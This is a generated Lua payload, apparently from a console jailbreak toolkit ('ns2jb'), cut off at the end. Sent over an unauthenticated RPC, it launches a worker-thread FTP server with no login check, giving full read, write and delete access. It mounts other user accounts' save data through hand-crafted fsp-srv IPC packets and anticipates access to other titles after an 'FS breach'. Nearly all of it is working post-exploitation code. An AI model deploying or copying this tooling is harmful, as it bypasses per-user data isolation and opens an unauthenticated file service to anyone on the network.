-- FTP-in-a-love.thread experiment: a second FTP server owned by a worker
-- VM, next to the untouched main FTP (:5000/:5001) and RPC (:9026).
-- GENERATED FILE - do not edit by hand; regenerate with
--   python3 tools/make_ftp_thread.py
-- Nothing here auto-loads and the main services keep running. The worker
-- uses love.filesystem DIRECTLY (worker states bypass the main-state
-- write guard) and mounts other users' saves via fsp-srv cmd51 clones.
--
-- Mount targets are the non-current account uids; override per run:
--   rpc.py <ip> '_G.__BL_FTP_MOUNT_UIDS={"<uid>",...}'
--   rpc.py <ip> --file payloads/ftp_thread.lua
--   ftp://<ip>:5010/save/account/<uid>/
--
-- Usage:
--   python3 rpc.py <ip> --file payloads/ftp_thread.lua     (start)
--   python3 rpc.py <ip> 'return __BL_FTP_THREAD.report()'   (status)
--   python3 rpc.py <ip> 'return __BL_FTP_THREAD.stop()'    (stop)
local stamp=require("bl.stamp")
local log=require("bl.log")
assert(BL and BL.state=="serving" and BL.info and BL.info.sdk_base
       and BL.info.off and BL.info.off.socket,"launcher not serving/resolved")
assert(stamp.compute(),"launcher changed")
do
    -- Never call methods on a previous Thread object: this port has
    -- hard-crashed under that. Liveness via the thread-error counter.
    local old=rawget(_G,"__BL_FTP_THREAD")
    if old then
        local hooks=require("bl.hooks")
        local died=(hooks.thread_errors or 0)>(old.thread_errors or -1)
        assert(old.terminal or died,
            "previous worker still running: call stop() and poll report() first")
    end
end
assert(love.thread and love.thread.newThread and love.thread.getChannel,
       "love.thread unavailable in this build")

local CONTROL_PORT, PASV_PORT = 5010, 5011
local MODS={}
for _,name in ipairs({"bl/jffi.lua","bl/ffi_call.lua",
                      "bl/socket_types.lua","bl/socket.lua"}) do
    local src=love.filesystem.read(name)
    assert(type(src)=="string" and #src>0,"cannot read "..name)
    MODS[name]=src
end
-- Mount target accounts: the non-current users whose saves the FTP server
-- exposes under save/account/<uid>. Override per run by setting
-- _G.__BL_FTP_MOUNT_UIDS (array of 32-hex uid strings) before uploading
-- this payload; the default is this console's known account list.
local DEFAULT_MOUNT_UIDS={
    "REDACTED_UID",
    "REDACTED_UID",
    "REDACTED_UID",
    "REDACTED_UID",
}
local MOUNT_UIDS=rawget(_G,"__BL_FTP_MOUNT_UIDS") or DEFAULT_MOUNT_UIDS
assert(type(MOUNT_UIDS)=="table","__BL_FTP_MOUNT_UIDS must be an array")
local FTP_SRC=[==[-- FTP command/filesystem core; no native calls here. bl.ftp_server supplies
-- nonblocking control/data sockets and PASV 150/226 sequencing.
--
-- Mounts: the server routes paths to filesystem backends. The root is the
-- default backend (options.fs, normally love.filesystem = the launcher's
-- own SDK-mounted save). options.mounts adds backends under subpaths that
-- follow the Switch's own save-data taxonomy, e.g. save/account/<uid> is
-- Account save data for a user - the current user's is the same save the
-- root also shows, other users' are supplied by the caller (IPC clones).
-- Future mounts (save/cache, save/system, other titles after an FS
-- breach) are just more entries in options.mounts.
--
-- There is deliberately NO content allowlist: within a mount everything is
-- readable, writable and deletable. This is an operator tool on the
-- operator's own console; the trust boundary is the LAN, the same as the
-- unauthenticated RPC. The path SANITIZER stays (traversal, NUL,
-- backslash and component limits are correctness, not policy), as does
-- the upload size cap.
local M = {}
local MAX_UPLOAD = 1024 * 1024

local function path(cwd, raw)
    if type(raw) ~= "string" or raw:find("%z") or raw:find("\\", 1, true) then return nil end
    local parts = {}
    if raw:sub(1, 1) ~= "/" then
        for part in cwd:gmatch("[^/]+") do parts[#parts + 1] = part end
    end
    for part in raw:gmatch("[^/]+") do
        if part == ".." then return nil end
        if part ~= "." then
            if not part:match("^[%w_%.%-]+$") then return nil end
            parts[#parts + 1] = part
        end
    end
    return table.concat(parts, "/")
end

function M.new(fs, options)
    options = options or {}
    assert(fs, "FTP requires a filesystem")
    assert(type(fs.getInfo) == "function" and type(fs.read) == "function"
           and type(fs.write) == "function" and type(fs.remove) == "function"
           and type(fs.getDirectoryItems) == "function",
           "backend must implement getInfo/read/write/remove/getDirectoryItems")
    local function sanitized_rel(p)
        if type(p) ~= "string" or #p == 0 or #p > 256 then return false end
        if p:sub(1, 1) == "/" or p:sub(-1) == "/" or p:find("//", 1, true) then
            return false
        end
        for seg in p:gmatch("[^/]+") do
            if not seg:match("^[%w_%.%-]+$") then return false end
        end
        return true
    end
    for _, mount in ipairs(options.mounts or {}) do
        assert(sanitized_rel(mount.prefix),
               "mount prefix must be a sanitized relative path")
        assert(type(mount.fs) == "table"
               and type(mount.fs.getInfo) == "function",
               "mount needs a backend")
    end
    local ip, port = options.ip, options.port
    local self = { cwd = "", fs = fs, mounts = options.mounts or {} }

    -- ------------------------------------------------------ mount routing
    -- The next path segments of every mount prefix below p: listing a
    -- synthetic mount level (save, save/account) without touching a
    -- backend. Returns nil when p is not on the synthetic mount tree.
    local function mount_children(p)
        local base = (p == "") and "" or (p .. "/")
        local out, seen = {}, {}
        for _, mount in ipairs(self.mounts) do
            if mount.prefix == p then return nil end
            if mount.prefix:sub(1, #base) == base then
                local seg = mount.prefix:sub(#base + 1):match("^([^/]+)")
                if seg and not seen[seg] then
                    seen[seg] = true
                    out[#out + 1] = seg
                end
            end
        end
        if #out == 0 then return nil end
        return out
    end

    -- backend, subpath, is_mount_root
    local function resolve(p)
        for _, mount in ipairs(self.mounts) do
            if p == mount.prefix then
                return mount.fs, "", true
            end
            if p:sub(1, #mount.prefix + 1) == mount.prefix .. "/" then
                return mount.fs, p:sub(#mount.prefix + 2), false
            end
        end
        return fs, p, false
    end

    local function vstat(p)
        local kids = mount_children(p)
        if kids then return { type = "directory", synthetic = true } end
        local backend, sub, is_root = resolve(p)
        if is_root then return { type = "directory" } end
        if sub == "" and p ~= "" then return nil end
        return backend.getInfo(sub)
    end

    -- Backend entries plus any synthetic mount children: the root shows
    -- the launcher save AND the mount tree.
    local function vlist(p)
        local backend, sub, is_root = resolve(p)
        local items = backend.getDirectoryItems(is_root and "" or sub) or {}
        local kids = mount_children(p)
        if kids then
            for _, k in ipairs(kids) do items[#items + 1] = k end
        end
        return items
    end

    function self:handle(line)
        if type(line) ~= "string" or #line > 1024 then return "500 command too long" end
        local cmd, arg = line:match("^(%a+)%s*(.-)%s*$")
        cmd, arg = (cmd or ""):upper(), arg or ""
        -- No credential gate: the LAN is the trust boundary, like the RPC.
        if cmd == "USER" or cmd == "PASS" then return "230 logged in" end
        if cmd == "QUIT" then return "221 bye", { op = "close" } end
        if cmd == "SYST" then return "215 UNIX Type: L8" end
        if cmd == "FEAT" then return "211-Features\r\n SIZE\r\n EPSV\r\n211 End" end
        if cmd == "TYPE" then return arg:match("^[AI]$") and "200 type set" or "504 unsupported type" end
        if cmd == "MODE" then return arg == "S" and "200 stream mode" or "504 unsupported mode" end
        if cmd == "STRU" then return arg == "F" and "200 file structure" or "504 unsupported structure" end
        if cmd == "NOOP" then return "200 ok" end
        if cmd == "PWD" or cmd == "XPWD" then return ('257 "/%s"'):format(self.cwd) end
        if cmd == "CDUP" then self.cwd = ""; return "250 directory changed" end
        if cmd == "MKD" or cmd == "XMKD" then
            local p = path(self.cwd, arg)
            if not p or p == "" then return "550 invalid directory" end
            if vstat(p) then return "550 already exists" end
            local backend, sub, is_root = resolve(p)
            if is_root then return "550 cannot create a mount root" end
            if not backend.createDirectory then return "502 not implemented" end
            local ok = backend.createDirectory(sub)
            return ok and ('257 "/%s"'):format(p) or "550 create failed"
        end
        if cmd == "CWD" then
            local p = path(self.cwd, arg)
            local info = p and vstat(p)
            if info and info.type == "directory" then
                self.cwd = p
                return "250 directory changed"
            end
            return "550 not a directory"
        end
        if cmd == "PASV" then
            local a,b,c,d
            if type(ip) == "string" then a,b,c,d = ip:match("^(%d+)%.(%d+)%.(%d+)%.(%d+)$") end
            if not a or type(port) ~= "number" or port < 1 or port > 65535 or
               math.max(tonumber(a),tonumber(b),tonumber(c),tonumber(d)) > 255 then
                return "425 passive listener unavailable"
            end
            return ("227 Entering Passive Mode (%s,%s,%s,%s,%d,%d)"):format(
                a,b,c,d,math.floor(port/256),port%256)
        end
        -- Extended passive mode: same shared listener, no address encoding.
        if cmd == "EPSV" then
            if type(port) ~= "number" or port < 1 or port > 65535 then
                return "425 passive listener unavailable"
            end
            return ("229 Entering Extended Passive Mode (|||%d|)"):format(port)
        end
        -- DELE: any file on any mount.
        if cmd == "DELE" then
            local p = path(self.cwd, arg)
            if not p or p == "" then return "550 invalid path" end
            local info = vstat(p)
            if not info then return "550 not found" end
            if info.type ~= "file" then return "550 not a file" end
            local backend, sub = resolve(p)
            if not backend.remove then return "502 not implemented" end
            local ok = backend.remove(sub)
            return ok and ("250 deleted " .. p) or "550 delete failed"
        end
        -- RMD: any EMPTY directory on a backend; the synthetic mount tree
        -- itself (save, save/account) is not a real directory.
        if cmd == "RMD" or cmd == "XRMD" then
            local p = path(self.cwd, arg)
            if not p or p == "" then return "550 invalid path" end
            if mount_children(p) then
                return "550 the mount tree is not a real directory"
            end
            local backend, sub, is_root = resolve(p)
            if is_root then return "550 cannot remove a mount root" end
            local info = backend.getInfo(sub)
            if not info then return "550 not found" end
            if info.type ~= "directory" then return "550 not a directory" end
            if not backend.remove then return "502 not implemented" end
            local ok = backend.remove(sub)
            return ok and "250 directory removed" or "550 remove failed (not empty?)"
        end
        if cmd == "SIZE" then
            local p = path(self.cwd, arg)
            local info = p and vstat(p)
            return info and info.type == "file"
                and ("213 %d"):format(info.size or 0) or "550 not found"
        end
        if cmd == "LIST" or cmd == "NLST" then
            local p = path(self.cwd, arg)
            if not p then return "550 invalid directory" end
            local info = vstat(p)
            if not (info and info.type == "directory") then
                return "550 not a directory"
            end
            local entries = vlist(p)
            local out = {}
            for _, entry in ipairs(entries or {}) do
                if cmd == "NLST" then
                    out[#out + 1] = entry
                else
                    local name = (p == "" and entry or p .. "/" .. entry)
                    local einfo = vstat(name)
                    if einfo then
                        out[#out + 1] = ("%s 1 nx nx %10d Jan 01 00:00 %s"):format(
                            einfo.type == "directory" and "drwxr-xr-x" or "-rw-r--r--",
                            einfo.size or 0, entry)
                    end
                end
            end
            table.sort(out)
            return "150 opening data connection", { op = "send", path = p,
                data = table.concat(out, "\r\n") .. "\r\n" }
        end
        if cmd == "RETR" then
            local p = path(self.cwd, arg)
            if not p then return "550 invalid path" end
            local backend, sub, is_root = resolve(p)
            if is_root then return "550 not a file" end
            local data = backend.read(sub)
            if not data then return "550 not found" end
            return "150 opening data connection", { op = "send", path = p, data = data }
        end
        if cmd == "STOR" then
            local p = path(self.cwd, arg)
            if not p or p == "" then return "550 invalid path" end
            if mount_children(p) then return "550 invalid path" end
            local backend, sub, is_root = resolve(p)
            if is_root then return "550 cannot replace a mount root" end
            return "150 opening data connection", { op = "receive", path = p,
                max_bytes = MAX_UPLOAD,
                complete = function(data)
                    if type(data) ~= "string" or #data > MAX_UPLOAD then
                        return "552 upload exceeds limit"
                    end
                    -- backends may not create missing parents
                    local dir = sub:match("^(.*)/[^/]+$")
                    if dir and dir ~= "" and not backend.getInfo(dir)
                       and backend.createDirectory then
                        backend.createDirectory(dir)
                    end
                    local ok = backend.write(sub, data)
                    return ok and "226 stored" or "550 write failed"
                end }
        end
        return "502 command not implemented"
    end
    return self
end

return M
]==]
local FTP_SERVER_SRC=[==[-- Bounded main-thread FTP control/data state machine. The injected io
-- transport MUST be nonblocking; this file contains no native calls.
-- USER/PASS are accepted without being checked: there is no authentication.
-- STOR writes only launcher .lua paths (bl.ftp gate).
--
-- Concurrency: a small fixed number of control sessions, because one slot
-- made an abandoned client (a crashed script, a closed file manager) lock
-- the service out until its 15s timeout expired.
--
-- The passive listener is shared, so a data connection is bound to the
-- session whose control peer ADDRESS matches it, and connections that match
-- nobody are accepted and dropped. Without that, a connection left queued
-- in the listener backlog by an abandoned transfer was handed to the next
-- transfer, which then reported a successful send into a dead socket while
-- the real client waited forever.
local ftp = require("bl.ftp")
local M = {}
local CHUNK, MAX_COMMAND, DATA_WAIT = 4096, 8192, 15
local CONTROL_IDLE, TRANSFER_IDLE = 90, 30
local MAX_SESSIONS = 4

-- "192.168.1.5:51000" -> "192.168.1.5". Ports differ between the control
-- and data connections, so only the address may be compared.
local function host_of(peer)
    if type(peer) ~= "string" then return nil end
    return peer:match("^([^:]+):") or peer
end

function M.new(io, fs, control_listener, passive_listener, ip, passive_port, clock, on_event, session_options)
    assert(io and fs and control_listener and passive_listener and ip and passive_port)
    clock = clock or function() return love.timer.getTime() end
    local self = { io=io, fs=fs, control_listener=control_listener,
                   passive_listener=passive_listener, client=nil,
                   sessions={}, transfers=0, commands=0, max_sessions=MAX_SESSIONS }
    local function emit(kind, detail)
        if on_event then pcall(on_event,kind,detail) end
    end
    local function enqueue(st, line)
        st.out = st.out .. line .. "\r\n"
    end
    local function drop_data(st, reason)
        if st.data_fd then
            io.close(st.data_fd)
            emit("data-disconnect", ("%s fd=%s %s"):format(
                st.data_peer or "peer unknown",tostring(st.data_fd),reason or "done"))
            st.data_fd=nil
        end
        st.data_peer=nil
        st.plan, st.pasv = nil, false
        st.parts, st.total, st.data_pos = nil, nil, nil
    end
    local function forget(st, reason)
        drop_data(st,reason)
        io.close(st.fd)
        for i,other in ipairs(self.sessions) do
            if other==st then table.remove(self.sessions,i); break end
        end
        if self.client==st then self.client=self.sessions[1] end
        emit("disconnect", ("%s fd=%s %s"):format(
            st.peer or "peer unknown",tostring(st.fd),reason or "done"))
    end

    -- close(reason) keeps its single-session meaning for the ACTIVE session.
    function self:close(reason)
        local st = self.client
        if not st then return end
        forget(st, reason)
    end

    function self:close_all(reason)
        while self.sessions[1] do forget(self.sessions[1], reason) end
    end

    -- Accept and discard every connection queued on the passive listener
    -- that no session is waiting for. Runs when a session arms a transfer,
    -- so a stale connection can never be mistaken for the real client.
    local function purge_passive(expect_host)
        local dropped = 0
        for _ = 1, 8 do
            local fd, peer = io.accept(self.passive_listener)
            if not fd then break end
            if expect_host and host_of(peer) == expect_host then
                return fd, peer, dropped
            end
            io.close(fd)
            dropped = dropped + 1
            emit("data-disconnect", ("%s stale queued data connection dropped")
                :format(peer or "peer unknown"))
        end
        return nil, nil, dropped
    end
    self.purge_passive = purge_passive

    local function accept_control()
        local fd, peer_or_err = io.accept(self.control_listener)
        if not fd then
            return peer_or_err == "would_block" and "idle"
                or "accept: " .. tostring(peer_or_err)
        end
        if #self.sessions >= self.max_sessions then
            -- Refuse politely rather than silently queueing: the client sees
            -- a status instead of a hang, and existing transfers continue.
            io.send(fd,"421 too many connections\r\n")
            io.close(fd)
            emit("error",("refused %s: %d/%d sessions busy"):format(
                tostring(peer_or_err),#self.sessions,self.max_sessions))
            return "refused"
        end
        local st = {fd=fd,peer=peer_or_err,
                    core=ftp.new(fs,{ip=ip,port=passive_port,
                                     mounts=session_options and session_options.mounts}),
                    input="",out="",plan=nil,data_fd=nil,pasv=false,
                    closing=false,parts=nil,total=0,data_pos=1,
                    last_progress=clock()}
        self.sessions[#self.sessions+1]=st
        self.client=st
        emit("connect", ("%s fd=%s %d/%d"):format(peer_or_err or "peer unknown",
            tostring(fd),#self.sessions,self.max_sessions))
        enqueue(st,"220 Balatro launcher FTP")
        return "accepted"
    end

    -- One session's bounded slice of work.
    local function advance(st)
        self.client = st
        local timeout=st.plan and TRANSFER_IDLE or CONTROL_IDLE
        if clock()-st.last_progress>timeout then
            -- A roamed-away control/data socket need not report HUP promptly.
            -- Expire it so four stale sessions cannot fill the FTP cap.
            forget(st,"idle timeout")
            return "idle-timeout"
        end

        -- Drain one bounded control write per frame. Send the 150 response
        -- before accepting/transferring passive data, as ordinary FTP
        -- clients wait for that status before opening their data socket.
        if #st.out > 0 then
            local n, err = io.send(st.fd, st.out:sub(1,CHUNK))
            if not n then
                if err=="would_block" then return "waiting-control" end
                forget(st,"control send: " .. tostring(err))
                return "control send: " .. tostring(err)
            end
            if n <= 0 or n > math.min(#st.out,CHUNK) then
                forget(st,"bad control send count");return "bad control send count"
            end
            st.out = st.out:sub(n+1)
            st.last_progress=clock()
            return "control-written"
        end
        if st.closing then forget(st,"QUIT");return "closed" end

        if st.plan then
            if not st.data_fd then
                if clock() - st.plan_started > DATA_WAIT then
                    forget(st,"PASV data timeout")
                    return "data-timeout"
                end
                -- Only a connection from this session's control address is
                -- accepted; anything else queued is stale and is discarded.
                local fd, peer_or_err = purge_passive(host_of(st.peer))
                if not fd then return "waiting-data" end
                st.data_fd,st.data_peer=fd,peer_or_err
                st.last_progress=clock()
                emit("data-connect", ("%s fd=%s"):format(peer_or_err or "peer unknown",tostring(fd)))
                st.parts,st.total,st.data_pos={},0,1
                return "data-accepted"
            end
            if st.plan.op=="send" then
                local data=st.plan.data or ""
                if st.data_pos > #data then
                    emit("transfer", ("RETR/LIST %s %dB"):format(st.plan.path or "/",#data))
                    drop_data(st);self.transfers=self.transfers+1
                    enqueue(st,"226 transfer complete")
                    return "data-sent"
                end
                local n,err=io.send(st.data_fd,data:sub(st.data_pos,st.data_pos+CHUNK-1))
                if not n then
                    if err=="would_block" then return "waiting-data" end
                    emit("error","data send: "..tostring(err))
                    drop_data(st,"send error");enqueue(st,"426 data send failed")
                    return "data-send-error"
                end
                if n<=0 or n>math.min(CHUNK,#data-st.data_pos+1) then
                    emit("error","bad data send count")
                    drop_data(st,"send error");enqueue(st,"426 bad data send count")
                    return "data-send-error"
                end
                st.data_pos=st.data_pos+n
                st.last_progress=clock()
                return "data-writing"
            end
            if st.plan.op=="receive" then
                local data,err=io.recv(st.data_fd,CHUNK)
                if not data then
                    if err=="would_block" then return "waiting-data" end
                    emit("error","data recv: "..tostring(err))
                    drop_data(st,"recv error");enqueue(st,"426 data recv failed")
                    return "data-recv-error"
                end
                if #data>0 then
                    st.total=st.total+#data
                    if st.total>st.plan.max_bytes then
                        emit("error","STOR exceeded upload limit")
                        drop_data(st,"oversize");enqueue(st,"552 upload too large")
                        return "oversize"
                    end
                    st.parts[#st.parts+1]=data
                    st.last_progress=clock()
                    return "data-reading"
                end
                local result=st.plan.complete(table.concat(st.parts))
                emit("transfer", ("STOR %s %dB %s"):format(
                    st.plan.path or "?",st.total,tostring(result)))
                drop_data(st)
                self.transfers=self.transfers+1
                enqueue(st,result)
                return "data-received"
            end
            drop_data(st);enqueue(st,"451 unknown transfer")
            return "bad-plan"
        end

        -- Process at most ONE command per frame. Input may contain many
        -- commands; leftover lines remain buffered for subsequent frames.
        local newline=st.input:find("\n",1,true)
        if not newline then
            local data,err=io.recv(st.fd,CHUNK)
            if not data then
                if err=="would_block" then return "waiting-control" end
                forget(st,"control recv: " .. tostring(err))
                return "control recv: " .. tostring(err)
            end
            if #data==0 then forget(st,"client EOF");return "control-eof" end
            st.input=st.input..data
            st.last_progress=clock()
            if #st.input>MAX_COMMAND then
                enqueue(st,"500 command too long")
                st.input="";st.closing=true
                return "command-overflow"
            end
            return "control-read"
        end
        local line=st.input:sub(1,newline-1):gsub("\r$","")
        st.input=st.input:sub(newline+1)
        local command=(line:match("^(%a+)") or "?"):upper()
        local preview=command=="PASS" and "PASS [redacted]" or
                      line:gsub("[%c]"," "):sub(1,160)
        emit("command", ("%s %s"):format(st.peer or "peer unknown",preview))
        local reply,plan=st.core:handle(line)
        self.commands=self.commands+1
        st.last_progress=clock()
        if reply:match("^22[79] ") then
            -- Arming a passive transfer (PASV or EPSV): clear anything
            -- already queued, so a connection from an abandoned session
            -- cannot be mistaken for this client's.
            st.pasv=true
            local _,_,dropped=purge_passive(nil)
            if dropped>0 then
                emit("error",("discarded %d stale data connection(s)"):format(dropped))
            end
        end
        if plan and (plan.op=="send" or plan.op=="receive") then
            if not st.pasv then enqueue(st,"425 use PASV first");return "need-pasv" end
            st.plan=plan
            st.plan_started=clock()
        elseif plan and plan.op=="close" then
            st.closing=true
        end
        enqueue(st,reply)
        return "command"
    end

    -- Round-robin so one busy transfer cannot starve another session, and a
    -- new client is accepted even while transfers are in flight.
    function self:step()
        if #self.sessions == 0 then return accept_control() end
        local outcome = "idle"
        self.cursor = ((self.cursor or 0) % #self.sessions) + 1
        local st = self.sessions[self.cursor]
        if st then outcome = advance(st) end
        -- Always accept, even at the cap: a refused client must receive a
        -- status and a close rather than hang in the listener backlog.
        local accepted = accept_control()
        if accepted ~= "idle" then return accepted end
        return outcome
    end

    function self:sessions_open() return #self.sessions end
    return self
end

return M
]==]
local FS_SRC={[0]=[==[-- Data-only FS IPC packet encoder. No service calls or save writes.
-- Mirrors ns2jb commit 81d5bb1 engine/shared/ipc.cjs packet()/descriptor().
-- Values are bounded <2^39, exactly representable in Lua doubles.
local M = {}
local function whole(v, ceiling, label)
    assert(type(v)=="number" and v>=0 and v<ceiling and v%1==0,
           "invalid "..label)
    return v
end
local function u32(buf, at, value)
    whole(value, 0x100000000, "u32")
    for i=0,3 do
        buf[at+i]=value%256
        value=math.floor(value/256)
    end
end
local function write(buf, at, bytes)
    for i=1,#bytes do buf[at+i-1]=bytes:byte(i) end
end
local function desc(buf, at, spec)
    assert(type(spec)=="table","descriptor missing")
    local address=whole(spec.address,2^39,"descriptor address")
    local size=whole(spec.size,2^36,"descriptor size")
    local mode=spec.mode or 0
    assert(mode==0 or mode==1 or mode==3,"invalid descriptor mode")
    u32(buf,at,size%2^32)
    u32(buf,at+4,address%2^32)
    u32(buf,at+8,mode + math.floor(address/2^36)*4 +
                       math.floor(size/2^32)*2^24 +
                       (math.floor(address/2^32)%16)*2^28)
end
function M.packet(command,input,opts)
    command=whole(command,2^32,"command")
    input=input or ""
    opts=opts or {}
    assert(type(input)=="string","input must be bytes")
    local copies,send,receive=opts.copies or {},opts.send or {},opts.receive or {}
    assert(#copies<=15 and #send<=15 and #receive<=15,"too many descriptors")
    local special=opts.pid==true or #copies>0
    local buf={}
    for i=1,256 do buf[i]=0 end
    u32(buf,1,4+#send*2^20+#receive*2^24)
    u32(buf,5,math.ceil((32+#input)/4)+(special and 2^31 or 0))
    local at=9
    if special then
        u32(buf,at,(opts.pid and 1 or 0)+#copies*2)
        at=at+4
        if opts.pid then at=at+8 end
        for _,handle in ipairs(copies) do
            u32(buf,at,whole(handle,2^32,"copy handle"));at=at+4
        end
    end
    for _,spec in ipairs(send) do desc(buf,at,spec);at=at+12 end
    for _,spec in ipairs(receive) do desc(buf,at,spec);at=at+12 end
    at=math.floor((at-1+15)/16)*16+1
    assert(at+16+#input-1<=256,"CMIF input exceeds packet capacity")
    write(buf,at,"SFCI")
    u32(buf,at+8,command)
    write(buf,at+16,input)
    local chunks={}
    for i=1,256 do chunks[i]=string.char(buf[i]) end
    return table.concat(chunks)
end

-- Decode only a bounded CMIF response; malformed transport replies are
-- rejected before any caller can treat an unchecked handle as owned.
function M.response(bytes)
    assert(type(bytes)=="string" and #bytes==256,"invalid reply size")
    local function rd32(at)
        assert(at>=1 and at+3<=#bytes,"reply field outside buffer")
        local a,b,c,d=bytes:byte(at,at+3)
        return a+b*256+c*65536+d*16777216
    end
    local first,second=rd32(1),rd32(5)
    local at=9
    local copies,moves={},{}
    if second>=2^31 then
        local flags=rd32(at);at=at+4
        if flags%2==1 then at=at+8 end
        for _=1,math.floor(flags/2)%16 do
            copies[#copies+1]=rd32(at);at=at+4
        end
        for _=1,math.floor(flags/32)%16 do
            moves[#moves+1]=rd32(at);at=at+4
        end
    end
    at=at+math.floor(first/2^16)%16*8
    at=at+(math.floor(first/2^20)%16+
           math.floor(first/2^24)%16+
           math.floor(first/2^28)%16)*12
    at=math.floor((at-1+15)/16)*16+1
    assert(at+15<=#bytes and bytes:sub(at,at+3)=="SFCO","missing SFCO reply")
    local result=rd32(at+8)
    return {result=result,canonicalResult=result%2^22,
            copies=copies,moves=moves,data=bytes:sub(at+16)}
end
-- Direct RPC --file execution installs this DATA-ONLY encoder in RAM;
-- no file is written into savedata. Host-side require still returns M.
-- BL is injected into the RPC chunk's environment (not necessarily _G).
if type(BL)=="table" then _G.__BL_FS_IPC=M end
return M
]==],[1]=[==[-- Data-only path descriptor packet encoder, ported from ns2jb
-- engine/switch2/memory/paths.cjs (commit 81d5bb1). No service call or save
-- write. Send via generic RPC before service_free_space.lua.
local ipc=rawget(_G,"__BL_FS_IPC") or require("fs.ipc_packet")
local M={}
local function u32(buf,at,v)
    assert(type(v)=="number" and v>=0 and v<2^32 and v%1==0)
    for i=0,3 do buf[at+i]=v%256;v=math.floor(v/256) end
end
function M.packet(command,input,descriptors)
    input=input or ""
    assert(type(input)=="string" and type(descriptors)=="table" and
           #descriptors>=1 and #descriptors<=2,"invalid path descriptor count")
    local original=ipc.packet(command,input)
    local out={}
    for i=1,256 do out[i]=0 end
    for i=1,8 do out[i]=original:byte(i) end
    u32(out,1,4+#descriptors*2^16)
    local at=9 -- one-based counterpart to ns2jb's offset 8
    for index,item in ipairs(descriptors) do
        local a,size=item.address,item.size
        assert(type(a)=="number" and a>=0 and a<2^39 and a%1==0,
               "invalid path address")
        -- The descriptor's size field is 16 bits. 0x800 was the largest
        -- size the ported source ever used, not a protocol limit; the
        -- single-descriptor overflow delivery needs 0x2441. Keep a bound
        -- well inside the field and inside one request's buffers.
        assert(type(size)=="number" and size>0 and size<=0x4000 and size%1==0,
               "invalid path size")
        local word=(index-1)+size*2^16+
            (math.floor(a/2^36)%8)*2^6+
            (math.floor(a/2^32)%16)*2^12
        u32(out,at,word)
        u32(out,at+4,a%2^32)
        at=at+8
    end
    at=math.floor((at-1+15)/16)*16+1
    local body=original:sub(17,32+#input)
    assert(at+#body-1<=256,"path packet exceeds buffer")
    for i=1,#body do out[at+i-1]=body:byte(i) end
    local chars={}
    for i=1,256 do chars[i]=string.char(out[i]) end
    return table.concat(chars)
end
function M.one(command,address,size,input)
    return M.packet(command,input,{{address=address,size=size}})
end
if type(BL)=="table" then _G.__BL_FS_PATH=M end
return M
]==],[2]=[==[-- Data-only CMIF domain/control packets, port of ns2jb
-- engine/shared/domain.cjs commit 81d5bb1. NO service call, save write or
-- exploit trigger. Send after ipc_packet.lua through generic RPC --file.
local ffi=require("ffi")
local ipc=rawget(_G,"__BL_FS_IPC") or require("fs.ipc_packet")
local M={}
local function u32(b,at)
    local a,c,d,e=b:byte(at+1,at+4)
    assert(e,"short CMIF packet")
    return a+c*256+d*65536+e*16777216
end
local function put32(p,at,value)
    assert(type(value)=="number" and value>=0 and value<2^32 and value%1==0)
    ffi.cast("uint32_t*",p+at)[0]=value
end
local function check_id(id)
    assert(type(id)=="number" and id>0 and id<2^32 and id%1==0,"invalid domain object ID")
end
local function check_context(c)
    assert(type(c)=="number" and c>=0 and c<2^32 and c%1==0,"invalid domain context")
end
function M.data_start(packet)
    assert(type(packet)=="string" and #packet==256,"invalid CMIF packet")
    local first,second=u32(packet,0),u32(packet,4)
    local at=8
    if second>=2^31 then
        local special=u32(packet,at)
        at=at+4+(special%2==1 and 8 or 0)
        at=at+4*(math.floor(special/2)%16+math.floor(special/32)%16)
    end
    at=at+math.floor(first/2^16)%16*8
    at=at+(math.floor(first/2^20)%16+math.floor(first/2^24)%16+
           math.floor(first/2^28)%16)*12
    return math.floor((at+15)/16)*16
end
function M.control(command,input,context)
    input=input or "";context=context or 0
    check_context(context)
    local packet=ipc.packet(command,input)
    local p=ffi.new("uint8_t[256]")
    ffi.copy(p,packet,256)
    put32(p,0,context~=0 and 7 or 5)
    local at=M.data_start(packet)
    put32(p,at+4,context~=0 and 1 or 0)
    put32(p,at+12,context)
    return ffi.string(p,256)
end
function M.domain(object_id,command,input,opts)
    check_id(object_id)
    input=input or "";opts=opts or {}
    local context=opts.context or 0
    check_context(context)
    local options={pid=opts.pid,copies=opts.copies,
                   send=opts.send,receive=opts.receive}
    local packet=ipc.packet(command,input,options)
    local at=M.data_start(packet)
    assert(at+32+#input<=256,"domain request too large")
    local p=ffi.new("uint8_t[256]")
    ffi.copy(p,packet,256)
    local body=packet:sub(at+1,at+16+#input)
    ffi.copy(p+at+16,body,#body)
    ffi.fill(p+at,16,0)
    p[at]=1 -- SendMessage domain request
    ffi.cast("uint16_t*",p+at+2)[0]=16+#input
    put32(p,at+4,object_id)
    put32(p,at+12,context)
    put32(p,at+20,context~=0 and 1 or 0)
    put32(p,0,math.floor(u32(packet,0)/2^16)*2^16+(context~=0 and 6 or 4))
    put32(p,4,u32(packet,4)+4)
    return ffi.string(p,256)
end
function M.close_object(object_id,context)
    check_id(object_id)
    context=context or 0
    check_context(context)
    local p=ffi.new("uint8_t[256]")
    put32(p,0,context~=0 and 6 or 4)
    put32(p,4,8)
    p[16]=2 -- CloseObject
    put32(p,20,object_id)
    put32(p,28,context)
    return ffi.string(p,256)
end
function M.response(packet,domain,data_size)
    if not domain then
        local r=ipc.response(packet);r.objects={};return r
    end
    data_size=data_size or 0
    assert(type(data_size)=="number" and data_size>=0 and data_size%1==0)
    local at=M.data_start(packet)
    local count=u32(packet,at)
    local object_start=at+32+data_size
    local result_code=u32(packet,at+24)
    assert(object_start<=256 and (result_code~=0 or count<=math.floor((256-object_start)/4)),
           "invalid domain reply extent")
    local p=ffi.new("uint8_t[256]")
    ffi.copy(p,packet,256)
    -- ns2jb copies the ENTIRE tail left over the 16-byte domain header,
    -- not only SFCO. Otherwise ipc.response().data still points to SFCO
    -- instead of the reply's inline bytes (caught by GetSize control).
    local tail=packet:sub(at+17)
    ffi.copy(p+at,tail,#tail)
    local parsed=ipc.response(ffi.string(p,256))
    parsed.data=parsed.data:sub(1,data_size)
    parsed.objects={}
    if parsed.result==0 then
        for i=0,count-1 do parsed.objects[i+1]=u32(packet,object_start+i*4) end
    end
    return parsed
end
if type(BL)=="table" then _G.__BL_FS_DOMAIN=M end
return M
]==],[3]=[==[-- RPC-only payload; send with: python3 rpc.py <ip> --file payloads/fs/service_prepare.lua
local info=assert(BL and BL.info,"missing image")
assert(BL.state=="serving" and info.version=="1.0.1o-FULL","unknown image")
assert(BL.log.build_id~=nil and
